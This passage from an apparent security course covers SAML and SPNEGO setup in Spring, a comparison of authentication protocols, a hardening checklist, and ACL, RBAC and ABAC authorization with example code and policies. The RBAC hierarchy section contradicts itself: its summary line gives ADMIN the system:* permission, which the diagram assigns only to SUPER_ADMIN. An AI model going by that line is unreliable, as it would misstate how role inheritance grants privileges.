        X509Certificate certificate = loadCertificate("classpath:sp-certificate.crt");
        return Saml2X509Credential.signing(privateKey, certificate);
    }
}

// application.yml
/*
spring:
  security:
    saml2:
      relyingparty:
        registration:
          okta:
            entity-id: https://myapp.com/saml
            assertingparty:
              metadata-uri: https://idp.company.com/.well-known/saml-metadata
*/
```

---

## 6. PROTOCOL COMPARISON - When to Use What
```
┌─────────────────────────────────────────────────────────────────────────┐
│                      PROTOCOL COMPARISON                                │
├───────────────┬─────────────────────────────────────────────────────────┤
│               │ Basic     │ Kerberos  │ NTLM      │ SAML      │ OAuth/  │
│               │ Auth      │           │           │           │ OIDC    │
├───────────────┼───────────┼───────────┼───────────┼───────────┼─────────┤
│ Type          │ Per-      │ Ticket    │ Challenge │ Assertion │ Token   │
│               │ request   │ based     │ response  │ based     │ based   │
├───────────────┼───────────┼───────────┼───────────┼───────────┼─────────┤
│ SSO           │ No        │ Yes       │ No        │ Yes       │ Yes     │
├───────────────┼───────────┼───────────┼───────────┼───────────┼─────────┤
│ Federation    │ No        │ Limited   │ No        │ Yes       │ Yes     │
├───────────────┼───────────┼───────────┼───────────┼───────────┼─────────┤
│ Format        │ Text      │ Binary    │ Binary    │ XML       │ JSON    │
├───────────────┼───────────┼───────────┼───────────┼───────────┼─────────┤
│ Transport     │ HTTP      │ Native    │ Native    │ HTTP      │ HTTP    │
├───────────────┼───────────┼───────────┼───────────┼───────────┼─────────┤
│ Primary Use   │ Simple    │ Windows   │ Legacy    │ Enterprise│ Modern  │
│               │ APIs      │ Domain    │ Windows   │ SSO       │ Apps    │
├───────────────┼───────────┼───────────┼───────────┼───────────┼─────────┤
│ Complexity    │ Simple    │ Complex   │ Medium    │ Complex   │ Medium  │
├───────────────┼───────────┼───────────┼───────────┼───────────┼─────────┤
│ Year          │ 1996      │ 1988      │ 1993      │ 2005      │ 2012+   │
└───────────────┴───────────┴───────────┴───────────┴───────────┴─────────┘
```

### Decision Guide
```
┌─────────────────────────────────────────────────────────────────────────┐
│                      WHICH PROTOCOL TO USE?                             │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  SCENARIO 1: Windows Domain Environment                                 │
│  ─────────────────────────────────────────                              │
│  → Use KERBEROS (via Active Directory)                                  │
│  → Windows handles this automatically                                   │
│  → Fallback to NTLM only when necessary                                │
│                                                                         │
│                                                                         │
│  SCENARIO 2: Enterprise Web Apps (Internal)                             │
│  ───────────────────────────────────────────                            │
│  → Use SAML 2.0 with corporate IdP                                      │
│  → Integrate with existing AD/LDAP via IdP                              │
│  → Examples: Salesforce, Workday, custom apps                           │
│                                                                         │
│                                                                         │
│  SCENARIO 3: Consumer-Facing Web/Mobile Apps                            │
│  ────────────────────────────────────────────                           │
│  → Use OAuth 2.0 / OpenID Connect                                       │
│  → Social login (Google, Apple, Facebook)                               │
│  → JWT for API authentication                                           │
│  → (Covered in Sessions 11-13)                                          │
│                                                                         │
│                                                                         │
│  SCENARIO 4: Simple Internal API                                        │
│  ─────────────────────────────────                                      │
│  → Consider API Keys or JWT                                             │
│  → Basic Auth ONLY if: over HTTPS, non-sensitive, simple needs          │
│                                                                         │
│                                                                         │
│  SCENARIO 5: B2B Partner Integration                                    │
│  ────────────────────────────────────                                   │
│  → SAML 2.0 for enterprise partners                                     │
│  → OAuth 2.0 for API access                                             │
│  → Partner provides IdP, you're the SP                                  │
│                                                                         │
│                                                                         │
│  SCENARIO 6: Legacy Systems Integration                                 │
│  ──────────────────────────────────────                                 │
│  → May need NTLM or Kerberos                                           │
│  → Consider gateway/proxy for modern auth                               │
│  → Plan migration to modern protocols                                   │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

---

## 7. IMPLEMENTING SPNEGO (Kerberos over HTTP)
```
┌─────────────────────────────────────────────────────────────────────────┐
│                      SPNEGO - Kerberos for Web                          │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  SPNEGO = Simple and Protected GSSAPI Negotiation Mechanism             │
│  • Allows Kerberos authentication over HTTP                             │
│  • "Integrated Windows Authentication" in browsers                      │
│  • Transparent SSO for domain users accessing web apps                  │
│                                                                         │
│  FLOW:                                                                  │
│                                                                         │
│  1. Browser requests resource                                           │
│  2. Server responds: WWW-Authenticate: Negotiate                        │
│  3. Browser gets Kerberos ticket for server                             │
│  4. Browser sends: Authorization: Negotiate <base64-token>              │
│  5. Server validates ticket with KDC                                    │
│  6. Access granted                                                      │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
````

### SPNEGO in Spring Security

java

```java
@Configuration
@EnableWebSecurity
public class SpnegoSecurityConfig {
    
    @Value("${kerberos.service-principal}")
    private String servicePrincipal;  // HTTP/myapp.company.com@COMPANY.COM
    
    @Value("${kerberos.keytab-location}")
    private String keytabLocation;  // /etc/keytabs/myapp.keytab
    
    @Bean
    public SecurityFilterChain filterChain(HttpSecurity http) throws Exception {
        http
            .authorizeHttpRequests(auth -> auth
                .requestMatchers("/api/**").authenticated()
                .anyRequest().permitAll()
            )
            .addFilterBefore(spnegoAuthenticationProcessingFilter(), 
                             BasicAuthenticationFilter.class)
            .exceptionHandling(ex -> ex
                .authenticationEntryPoint(spnegoEntryPoint())
            );
        
        return http.build();
    }
    
    @Bean
    public SpnegoAuthenticationProcessingFilter spnegoAuthenticationProcessingFilter() {
        SpnegoAuthenticationProcessingFilter filter = 
            new SpnegoAuthenticationProcessingFilter();
        filter.setAuthenticationManager(authenticationManager());
        return filter;
    }
    
    @Bean
    public SpnegoEntryPoint spnegoEntryPoint() {
        return new SpnegoEntryPoint();  // Returns WWW-Authenticate: Negotiate
    }
    
    @Bean
    public AuthenticationManager authenticationManager() {
        return new ProviderManager(kerberosServiceAuthenticationProvider());
    }
    
    @Bean
    public KerberosServiceAuthenticationProvider kerberosServiceAuthenticationProvider() {
        KerberosServiceAuthenticationProvider provider = 
            new KerberosServiceAuthenticationProvider();
        provider.setTicketValidator(sunJaasKerberosTicketValidator());
        provider.setUserDetailsService(ldapUserDetailsService());
        return provider;
    }
    
    @Bean
    public SunJaasKerberosTicketValidator sunJaasKerberosTicketValidator() {
        SunJaasKerberosTicketValidator validator = 
            new SunJaasKerberosTicketValidator();
        validator.setServicePrincipal(servicePrincipal);
        validator.setKeyTabLocation(new FileSystemResource(keytabLocation));
        return validator;
    }
    
    @Bean
    public LdapUserDetailsService ldapUserDetailsService() {
        // After Kerberos auth, load user details from LDAP/AD
        // (Covered in Session 14)
        return new LdapUserDetailsService(ldapSearch, ldapAuthoritiesPopulator);
    }
}
```

---

## ✅ SECURITY CHECKLIST FOR SESSION 8
```
□ Never use Basic Auth over HTTP (only HTTPS)
□ Avoid Digest Auth - use TLS + modern auth instead
□ In Windows environments, prefer Kerberos over NTLM
□ Disable NTLMv1, only allow NTLMv2 if NTLM needed
□ Protect Kerberos service account passwords (Kerberoasting defense)
□ SAML: Always validate signatures
□ SAML: Validate issuer, audience, timestamps
□ SAML: Prevent replay attacks (track assertion IDs)
□ SAML: Disable XML external entities (XXE prevention)
□ Protect IdP signing certificates (Golden SAML defense)
□ Monitor for suspicious authentication patterns
□ Have migration plan from legacy protocols
```

---

## 🚫 COMMON MISTAKES
```
1. "Basic Auth is fine, we're using HTTPS"
   → HTTPS helps, but credentials still in every request, cached, logged.
   → Use tokens or sessions instead.

2. "We use Kerberos so we're secure"
   → Kerberos is secure IF configured properly.
   → Weak service passwords → Kerberoasting.
   → Unprotected tickets → Pass-the-Ticket.

3. "NTLM fallback is OK for compatibility"
   → NTLM has known weaknesses (Pass-the-Hash, Relay).
   → Monitor and minimize NTLM usage.

4. "We trust SAML assertions from the IdP"
   → Always validate signatures!
   → Unsigned/incorrectly signed assertions = easy forgery.

5. "Our SAML implementation accepts any assertion"
   → Must validate: issuer, audience, timestamps, signature.
   → Loose validation = security bypass.

6. "We store the IdP certificate in code"
   → Certificates expire, need rotation.
   → Use metadata URL for automatic updates.
```

---

##  SESSION 8 COMPLETE 

**Key Takeaways:**
- Basic/Digest Auth: Legacy, avoid in modern systems
- Kerberos: Powerful SSO for Windows domains, protect tickets and keys
- NTLM: Legacy, minimize usage, known weaknesses
- SAML 2.0: Enterprise SSO standard, validate everything
- Choose protocol based on use case, not familiarity

# SESSION 9 AUTHORIZATION MODELS Who Can Do What? - RBAC, ABAC, ACL Deep Dive

## 1. AUTHENTICATION VS AUTHORIZATION - Crystal Clear

```
┌─────────────────────────────────────────────────────────────────────────┐
│                  AUTHENTICATION VS AUTHORIZATION                        │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  ┌─────────────────────────────────────────────────────────────────┐    │
│  │  AUTHENTICATION (AuthN)                                         │    │
│  │  ──────────────────────                                         │    │
│  │  Question: "WHO are you?"                                       │    │
│  │  Process:  Verify identity                                      │    │
│  │  Methods:  Password, MFA, biometrics, certificates              │    │
│  │  Result:   User identity confirmed                              │    │
│  │  HTTP:     401 Unauthorized (really means "unauthenticated")    │    │
│  │                                                                 │    │
│  │  Example: Showing your passport at airport security             │    │
│  └─────────────────────────────────────────────────────────────────┘    │
│                                                                         │
│                              ↓                                          │
│                                                                         │
│  ┌─────────────────────────────────────────────────────────────────┐    │
│  │  AUTHORIZATION (AuthZ)                                          │    │
│  │  ─────────────────────                                          │    │
│  │  Question: "WHAT can you do?"                                   │    │
│  │  Process:  Check permissions                                    │    │
│  │  Methods:  Roles, policies, attributes, rules                   │    │
│  │  Result:   Access granted or denied                             │    │
│  │  HTTP:     403 Forbidden (you're authenticated but not allowed) │    │
│  │                                                                 │    │
│  │  Example: Boarding pass says you can board Flight 123, Gate B   │    │
│  │           But NOT enter First Class lounge                      │    │
│  └─────────────────────────────────────────────────────────────────┘    │
│                                                                         │
│                                                                         │
│  FLOW:                                                                  │
│                                                                         │
│  Request → Is user authenticated? ──NO──→ 401 Unauthorized              │
│                    │                                                    │
│                   YES                                                   │
│                    ↓                                                    │
│            Is user authorized? ──NO──→ 403 Forbidden                    │
│                    │                                                    │
│                   YES                                                   │
│                    ↓                                                    │
│              Process Request ──→ 200 OK                                 │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

---

## 2. ACCESS CONTROL LIST (ACL) - The Foundation

### What is ACL?

```
┌─────────────────────────────────────────────────────────────────────────┐
│                      ACCESS CONTROL LIST (ACL)                          │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  ACL = Direct mapping of "WHO can do WHAT on WHICH resource"            │
│                                                                         │
│  Think of it like a guest list at a club:                               │
│  ┌───────────────────────────────────────────────────────┐              │
│  │  RESOURCE: VIP Room                                   │              │
│  │  ───────────────────────────────────────────────────  │              │
│  │  • Alice  → READ, WRITE                               │              │
│  │  • Bob    → READ                                      │              │
│  │  • Charlie → (no entry)                               │              │
│  └───────────────────────────────────────────────────────┘              │
│                                                                         │
│                                                                         │
│  FILE SYSTEM ACL EXAMPLE (Linux):                                       │
│                                                                         │
│  $ ls -la                                                               │
│  -rw-r--r--  1 alice  developers  4096 Jan 15 secret.txt                │
│   │││ │││ │││                                                           │
│   │││ │││ └── Others: read                                              │
│   │││ └───── Group (developers): read                                   │
│   └──────── Owner (alice): read + write                                 │
│                                                                         │
│                                                                         │
│  DATABASE ACL EXAMPLE:                                                  │
│  ┌────────────┬──────────────┬─────────────────────────┐                │
│  │ Resource   │ Principal    │ Permissions             │                │
│  ├────────────┼──────────────┼─────────────────────────┤                │
│  │ Document#1 │ user:alice   │ READ, WRITE, DELETE     │                │
│  │ Document#1 │ user:bob     │ READ                    │                │
│  │ Document#1 │ group:editors│ READ, WRITE             │                │
│  │ Document#2 │ user:alice   │ READ                    │                │
│  │ Document#2 │ user:charlie │ READ, WRITE, DELETE     │                │
│  └────────────┴──────────────┴─────────────────────────┘                │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

### ACL Pros and Cons

```
✅ ADVANTAGES:
- Simple to understand
- Fine-grained control per resource
- Easy to audit (who has access to what)
- Works well for file systems, documents

❌ DISADVANTAGES:
- Doesn't scale! (1000 users × 1000 resources = 1 million ACL entries)
- Hard to manage when users/resources change frequently
- No centralized policy (rules scattered across resources)
- "ACL explosion" in large systems

BEST FOR:
- Small systems with few users
- Document management systems
- File-based permissions
- When you need per-object permissions
```

### ACL Implementation in Spring

java

```java
// Spring Security ACL provides a complete ACL implementation
// build.gradle: implementation 'org.springframework.security:spring-security-acl'

@Configuration
@EnableGlobalMethodSecurity(prePostEnabled = true)
public class AclConfig {
    
    @Bean
    public AclService aclService() {
        return new JdbcMutableAclService(dataSource, lookupStrategy, aclCache);
    }
}

// Domain object
@Entity
public class Document {
    @Id
    private Long id;
    private String title;
    private String content;
    private Long ownerId;
}

// Service with ACL-based authorization
@Service
public class DocumentService {
    
    private final MutableAclService aclService;
    private final DocumentRepository repository;
    
    /**
     * Create document and set owner permissions
     */
    @Transactional
    public Document create(Document doc, Long ownerId) {
        Document saved = repository.save(doc);
        
        // Create ACL for new document
        ObjectIdentity oid = new ObjectIdentityImpl(Document.class, saved.getId());
        MutableAcl acl = aclService.createAcl(oid);
        
        // Grant owner full permissions
        PrincipalSid owner = new PrincipalSid(ownerId.toString());
        acl.insertAce(0, BasePermission.READ, owner, true);
        acl.insertAce(1, BasePermission.WRITE, owner, true);
        acl.insertAce(2, BasePermission.DELETE, owner, true);
        acl.insertAce(3, BasePermission.ADMINISTRATION, owner, true);
        
        aclService.updateAcl(acl);
        
        return saved;
    }
    
    /**
     * Share document with another user
     */
    @Transactional
    @PreAuthorize("hasPermission(#documentId, 'Document', 'ADMINISTRATION')")
    public void shareWith(Long documentId, Long userId, Permission permission) {
        ObjectIdentity oid = new ObjectIdentityImpl(Document.class, documentId);
        MutableAcl acl = (MutableAcl) aclService.readAclById(oid);
        
        PrincipalSid recipient = new PrincipalSid(userId.toString());
        acl.insertAce(acl.getEntries().size(), permission, recipient, true);
        
        aclService.updateAcl(acl);
    }
    
    /**
     * Read document - checks ACL automatically
     */
    @PostAuthorize("hasPermission(returnObject, 'READ')")
    public Document findById(Long id) {
        return repository.findById(id)
            .orElseThrow(() -> new NotFoundException("Document not found"));
    }
    
    /**
     * Update document - checks ACL automatically
     */
    @PreAuthorize("hasPermission(#doc, 'WRITE')")
    public Document update(Document doc) {
        return repository.save(doc);
    }
    
    /**
     * Delete document - checks ACL automatically
     */
    @PreAuthorize("hasPermission(#id, 'Document', 'DELETE')")
    public void delete(Long id) {
        // Also delete ACL entries
        ObjectIdentity oid = new ObjectIdentityImpl(Document.class, id);
        aclService.deleteAcl(oid, true);
        
        repository.deleteById(id);
    }
}
```

---
## 3. ROLE-BASED ACCESS CONTROL (RBAC) - The Standard

### What is RBAC?

**==RBAC = Permissions assigned to ROLES, users assigned to ROLES==**

```
┌─────────────────────────────────────────────────────────────────────────┐
│                  ROLE-BASED ACCESS CONTROL (RBAC)                       │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│                                                                         │
│  Instead of:  User → Permission                                         │
│  We have:     User → Role → Permission                                  │
│                                                                         │
│                                                                         │
│  ┌───────────────────────────────────────────────────────────────────┐  │
│  │                                                                   │  │
│  │   USERS              ROLES              PERMISSIONS               │  │
│  │   ─────              ─────              ───────────               │  │
│  │                                                                   │  │
│  │   Alice ────────→ ADMIN ─────────→ user:read                      │  │
│  │                      │              user:write                    │  │
│  │                      │              user:delete                   │  │
│  │                      │              report:read                   │  │
│  │                      │              report:write                  │  │
│  │                      │              settings:manage               │  │
│  │                                                                   │  │
│  │   Bob ──────────→ EDITOR ────────→ user:read                      │  │
│  │   Charlie ──────→              report:read                        │  │
│  │                                report:write                       │  │
│  │                                                                   │  │
│  │   David ────────→ VIEWER ────────→ user:read                      │  │
│  │   Eve ──────────→              report:read                        │  │
│  │   Frank ────────→                                                 │  │
│  │                                                                   │  │
│  └───────────────────────────────────────────────────────────────────┘  │
│                                                                         │
│                                                                         │
│  BENEFIT:                                                               │
│  • New employee joins? Assign role → instantly has all permissions      │
│  • Employee leaves? Remove role → instantly loses all permissions       │
│  • Need new permission? Add to role → all role members get it           │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

### RBAC Hierarchy
```
┌─────────────────────────────────────────────────────────────────────────┐
│                      RBAC HIERARCHY (RBAC1)                             │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  Roles can INHERIT from other roles!                                    │
│                                                                         │
│                        ┌───────────────┐                                │
│                        │  SUPER_ADMIN  │                                │
│                        │               │                                │
│                        │ • system:*    │                                │
│                        └───────┬───────┘                                │
│                                │ inherits                               │
│                                ▼                                        │
│                        ┌───────────────┐                                │
│                        │    ADMIN      │                                │
│                        │               │                                │
│                        │ • user:*      │                                │
│                        │ • report:*    │                                │
│                        └───────┬───────┘                                │
│                                │ inherits                               │
│               ┌────────────────┼────────────────┐                       │
│               ▼                ▼                ▼                       │
│      ┌─────────────┐  ┌─────────────┐  ┌─────────────┐                  │
│      │   EDITOR    │  │  MODERATOR  │  │   ANALYST   │                  │
│      │             │  │             │  │             │                  │
│      │ • doc:write │  │ • user:ban  │  │ • report:*  │                  │
│      │ • doc:read  │  │ • comment:* │  │ • data:read │                  │
│      └──────┬──────┘  └─────────────┘  └─────────────┘                  │
│             │ inherits                                                  │
│             ▼                                                           │
│      ┌─────────────┐                                                    │
│      │   VIEWER    │                                                    │
│      │             │                                                    │
│      │ • doc:read  │  ← Base role, everyone starts here                 │
│      └─────────────┘                                                    │
│                                                                         │
│                                                                         │
│  ADMIN has: system:*, user:*, report:*, doc:write, doc:read             │
│  (everything from ADMIN + EDITOR + VIEWER)                              │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

### RBAC with Constraints (RBAC2)
```
┌─────────────────────────────────────────────────────────────────────────┐
│                      RBAC CONSTRAINTS                                   │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  SEPARATION OF DUTIES (SoD):                                            │
│  Some roles should NEVER be assigned to the same user                   │
│                                                                         │
│  Example - Financial Controls:                                          │
│  ┌─────────────────────────────────────────────────────────────────┐    │
│  │                                                                 │    │
│  │  PAYMENT_REQUESTER ←─── MUTUALLY EXCLUSIVE ───→ PAYMENT_APPROVER│    │
│  │                                                                 │    │
│  │  Person who requests payment CANNOT approve their own payment   │    │
│  │  (prevents fraud)                                               │    │
│  │                                                                 │    │
│  └─────────────────────────────────────────────────────────────────┘    │
│                                                                         │
│  Example - Security Controls:                                           │
│  ┌─────────────────────────────────────────────────────────────────┐    │
│  │                                                                 │    │
│  │  DEVELOPER ←─── MUTUALLY EXCLUSIVE ───→ PRODUCTION_DEPLOYER     │    │
│  │                                                                 │    │
│  │  Developer cannot deploy their own code to production           │    │
│  │  (requires peer review)                                         │    │
│  │                                                                 │    │
│  └─────────────────────────────────────────────────────────────────┘    │
│                                                                         │
│                                                                         │
│  CARDINALITY CONSTRAINTS:                                               │
│  • Max users per role: "Only 2 people can be SUPER_ADMIN"               │
│  • Max roles per user: "User can have max 3 roles"                      │
│                                                                         │
│                                                                         │
│  PREREQUISITE CONSTRAINTS:                                              │
│  • "Must have EMPLOYEE role before getting MANAGER role"                │
│  • "Must complete security training before getting ADMIN role"          │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
````

### RBAC Implementation in Spring Security

```java
// Database Schema
@Entity
@Table(name = "users")
public class User {
    @Id
    @GeneratedValue(strategy = GenerationType.IDENTITY)
    private Long id;
    
    private String username;
    private String passwordHash;
    
    @ManyToMany(fetch = FetchType.EAGER)
    @JoinTable(
        name = "user_roles",
        joinColumns = @JoinColumn(name = "user_id"),
        inverseJoinColumns = @JoinColumn(name = "role_id")
    )
    private Set<Role> roles = new HashSet<>();
}

@Entity
@Table(name = "roles")
public class Role {
    @Id
    @GeneratedValue(strategy = GenerationType.IDENTITY)
    private Long id;
    
    private String name;  // ADMIN, EDITOR, VIEWER
    
    @ManyToMany(fetch = FetchType.EAGER)
    @JoinTable(
        name = "role_permissions",
        joinColumns = @JoinColumn(name = "role_id"),
        inverseJoinColumns = @JoinColumn(name = "permission_id")
    )
    private Set<Permission> permissions = new HashSet<>();
    
    // Role hierarchy
    @ManyToOne
    @JoinColumn(name = "parent_role_id")
    private Role parentRole;
}

@Entity
@Table(name = "permissions")
public class Permission {
    @Id
    @GeneratedValue(strategy = GenerationType.IDENTITY)
    private Long id;
    
    private String name;  // user:read, user:write, report:delete
}

// UserDetailsService implementation
@Service
public class CustomUserDetailsService implements UserDetailsService {
    
    private final UserRepository userRepository;
    
    @Override
    public UserDetails loadUserByUsername(String username) {
        User user = userRepository.findByUsername(username)
            .orElseThrow(() -> new UsernameNotFoundException("User not found"));
        
        // Collect all permissions from all roles (including inherited)
        Set<GrantedAuthority> authorities = new HashSet<>();
        
        for (Role role : user.getRoles()) {
            collectPermissions(role, authorities);
        }
        
        return new org.springframework.security.core.userdetails.User(
            user.getUsername(),
            user.getPasswordHash(),
            authorities
        );
    }
    
    private void collectPermissions(Role role, Set<GrantedAuthority> authorities) {
        // Add role itself
        authorities.add(new SimpleGrantedAuthority("ROLE_" + role.getName()));
        
        // Add all permissions of this role
        for (Permission permission : role.getPermissions()) {
            authorities.add(new SimpleGrantedAuthority(permission.getName()));
        }
        
        // Recursively add parent role permissions (hierarchy)
        if (role.getParentRole() != null) {
            collectPermissions(role.getParentRole(), authorities);
        }
    }
}

// Security configuration
@Configuration
@EnableWebSecurity
@EnableMethodSecurity
public class SecurityConfig {
    
    @Bean
    public SecurityFilterChain filterChain(HttpSecurity http) throws Exception {
        http
            .authorizeHttpRequests(auth -> auth
                // URL-based role checks
                .requestMatchers("/admin/**").hasRole("ADMIN")
                .requestMatchers("/reports/**").hasAnyRole("ADMIN", "ANALYST")
                .requestMatchers("/api/**").authenticated()
                .anyRequest().permitAll()
            );
        
        return http.build();
    }
    
    // Define role hierarchy
    @Bean
    public RoleHierarchy roleHierarchy() {
        RoleHierarchyImpl hierarchy = new RoleHierarchyImpl();
        hierarchy.setHierarchy("""
            ROLE_SUPER_ADMIN > ROLE_ADMIN
            ROLE_ADMIN > ROLE_EDITOR
            ROLE_ADMIN > ROLE_MODERATOR
            ROLE_ADMIN > ROLE_ANALYST
            ROLE_EDITOR > ROLE_VIEWER
            ROLE_ANALYST > ROLE_VIEWER
            """);
        return hierarchy;
    }
}

// Controller with method-level security
@RestController
@RequestMapping("/api/users")
public class UserController {
    
    // Only ADMIN can list all users
    @GetMapping
    @PreAuthorize("hasRole('ADMIN')")
    public List<User> listAll() {
        return userService.findAll();
    }
    
    // ADMIN or owner can view profile
    @GetMapping("/{id}")
    @PreAuthorize("hasRole('ADMIN') or #id == authentication.principal.id")
    public User getById(@PathVariable Long id) {
        return userService.findById(id);
    }
    
    // Permission-based check
    @PostMapping
    @PreAuthorize("hasAuthority('user:write')")
    public User create(@RequestBody CreateUserRequest request) {
        return userService.create(request);
    }
    
    // Multiple conditions
    @DeleteMapping("/{id}")
    @PreAuthorize("hasAuthority('user:delete') and #id != authentication.principal.id")
    public void delete(@PathVariable Long id) {
        // Can't delete yourself!
        userService.delete(id);
    }
}
```

### RBAC Pros and Cons
```
✅ ADVANTAGES:
- Easy to understand and explain
- Scales well (new users just get roles)
- Easy to audit (who has what role)
- Industry standard (everyone knows it)
- Well supported by frameworks

❌ DISADVANTAGES:
- Role explosion in complex systems
- Coarse-grained (can't express "only during business hours")
- Hard to express dynamic rules
- Difficult for context-aware decisions

BEST FOR:
- Most business applications
- Clear organizational hierarchies
- When permissions map to job functions
- Systems with 10-50 roles
```

---
## 4. ATTRIBUTE-BASED ACCESS CONTROL (ABAC) - The Flexible Approach

### What is ABAC?

**==ABAC determines access rights by evaluating specific traits of the user, the resource, the intended action, and the current context against a set of security rules.==**

```
┌─────────────────────────────────────────────────────────────────────────┐
│                ATTRIBUTE-BASED ACCESS CONTROL (ABAC)                    │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  ABAC = Access decisions based on ATTRIBUTES of:                        │
│  • Subject (user)                                                       │
│  • Resource (object)                                                    │
│  • Action (operation)                                                   │
│  • Environment (context)                                                │
│                                                                         │
│                                                                         │
│  POLICY EXAMPLE:                                                        │
│  ┌─────────────────────────────────────────────────────────────────┐    │
│  │                                                                 │    │
│  │  "ALLOW if:                                                     │    │
│  │    subject.department == resource.department                    │    │
│  │    AND subject.clearanceLevel >= resource.classificationLevel   │    │
│  │    AND action IN ['read', 'write']                              │    │
│  │    AND environment.time BETWEEN '09:00' AND '18:00'             │    │
│  │    AND environment.location == 'office'"                        │    │
│  │                                                                 │    │
│  └─────────────────────────────────────────────────────────────────┘    │
│                                                                         │
│                                                                         │
│  ATTRIBUTES:                                                            │
│                                                                         │
│  ┌─────────────────┐     ┌─────────────────┐     ┌─────────────────┐    │
│  │    SUBJECT      │     │    RESOURCE     │     │   ENVIRONMENT   │    │
│  │   (User)        │     │   (Object)      │     │   (Context)     │    │
│  ├─────────────────┤     ├─────────────────┤     ├─────────────────┤    │
│  │ • id            │     │ • id            │     │ • time          │    │
│  │ • department    │     │ • type          │     │ • date          │    │
│  │ • title         │     │ • department    │     │ • location      │    │
│  │ • clearance     │     │ • classification│     │ • ip_address    │    │
│  │ • manager       │     │ • owner         │     │ • device_type   │    │
│  │ • projects      │     │ • created_at    │     │ • risk_score    │    │
│  │ • location      │     │ • sensitivity   │     │ • network_zone  │    │
│  └─────────────────┘     └─────────────────┘     └─────────────────┘    │
│                                                                         │
│                                                                         │
│  REAL EXAMPLES:                                                         │
│                                                                         │
│  "Doctors can view medical records of patients they are treating"       │
│  → subject.role == 'doctor'                                             │
│  → resource.type == 'medical_record'                                    │
│  → resource.patient_id IN subject.assigned_patients                     │
│                                                                         │
│  "Employees can edit documents in their department during work hours"   │
│  → subject.type == 'employee'                                           │
│  → subject.department == resource.department                            │
│  → action == 'edit'                                                     │
│  → environment.time BETWEEN '09:00' AND '18:00'                         │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

### ABAC Architecture (XACML)
```
┌─────────────────────────────────────────────────────────────────────────┐
│                      ABAC / XACML ARCHITECTURE                          │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│                           ┌─────────────────┐                           │
│                           │      PAP        │                           │
│                           │ Policy Admin    │                           │
│                           │ Point           │                           │
│                           │                 │                           │
│                           │ (Where policies │                           │
│                           │  are created)   │                           │
│                           └────────┬────────┘                           │
│                                    │ policies                           │
│                                    ▼                                    │
│  ┌──────────┐  request   ┌─────────────────┐   query   ┌────────────┐   │
│  │   PEP    │───────────►│      PDP        │◄─────────►│    PIP     │   │
│  │ Policy   │            │ Policy Decision │           │ Policy     │   │
│  │ Enforce- │            │ Point           │           │ Information│   │
│  │ ment     │◄───────────│                 │           │ Point      │   │
│  │ Point    │  decision  │ (Makes access   │           │            │   │
│  │          │            │  decisions)     │           │ (Fetches   │   │
│  │ (Your    │            │                 │           │ attributes)│   │
│  │  App)    │            └─────────────────┘           │            │   │
│  └──────────┘                                          │ • LDAP     │   │
│                                                        │ • Database │   │
│                                                        │ • HR System│   │
│                                                        │ • GeoIP    │   │
│                                                        └────────────┘   │
│                                                                         │
│  FLOW:                                                                  │
│  1. User tries to access resource (PEP intercepts)                      │
│  2. PEP sends authorization request to PDP                              │
│  3. PDP fetches needed attributes from PIP                              │
│  4. PDP evaluates policies against attributes                           │
│  5. PDP returns PERMIT or DENY                                          │
│  6. PEP enforces decision                                               │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

### ABAC Policy Examples
```json
┌─────────────────────────────────────────────────────────────────────────┐
│                      ABAC POLICY EXAMPLES                               │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  POLICY 1: Department-Based Access                                      │
│  ─────────────────────────────────                                      │
│  {                                                                      │
│    "id": "policy-dept-access",                                          │
│    "description": "Users can only access docs in their department",     │
│    "effect": "PERMIT",                                                  │
│    "condition": {                                                       │
│      "subject.department": { "equals": "resource.department" }          │
│    }                                                                    │
│  }                                                                      │
│                                                                         │
│                                                                         │
│  POLICY 2: Time-Based Access                                            │
│  ───────────────────────────                                            │
│  {                                                                      │
│    "id": "policy-business-hours",                                       │
│    "description": "Sensitive data only during business hours",          │
│    "effect": "PERMIT",                                                  │
│    "target": {                                                          │
│      "resource.sensitivity": "HIGH"                                     │
│    },                                                                   │
│    "condition": {                                                       │
│      "AND": [                                                           │
│        { "environment.hour": { "between": [9, 18] } },                  │
│        { "environment.dayOfWeek": { "in": ["MON","TUE","WED","THU","FRI"] } }│
│      ]                                                                  │
│    }                                                                    │
│  }                                                                      │
│                                                                         │
│                                                                         │
│  POLICY 3: Manager Approval                                             │
│  ──────────────────────────                                             │
│  {                                                                      │
│    "id": "policy-manager-access",                                       │
│    "description": "Managers can access their team's data",              │
│    "effect": "PERMIT",                                                  │
│    "condition": {                                                       │
│      "OR": [                                                            │
│        { "subject.id": { "equals": "resource.ownerId" } },              │
│        { "subject.id": { "equals": "resource.owner.managerId" } }       │
│      ]                                                                  │
│    }                                                                    │
│  }                                                                      │
│                                                                         │
│                                                                         │
│  POLICY 4: Location + Device Restrictions                               │
│  ─────────────────────────────────────────                              │
│  {                                                                      │
│    "id": "policy-secure-access",                                        │
│    "description": "PII only from office on managed devices",            │
│    "effect": "PERMIT",                                                  │
│    "target": {                                                          │
│      "resource.containsPII": true,                                      │
│      "action": "read"                                                   │
│    },                                                                   │
│    "condition": {                                                       │
│      "AND": [                                                           │
│        { "environment.ipRange": { "in": "10.0.0.0/8" } },              │
│        { "environment.deviceManaged": true }                            │
│      ]                                                                  │
│    }                                                                    │
│  }                                                                      │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
````

### ABAC Implementation in Spring


```java
// Custom ABAC Policy Decision Point
@Service
public class AbacPolicyDecisionPoint {
    
    private final PolicyRepository policyRepository;
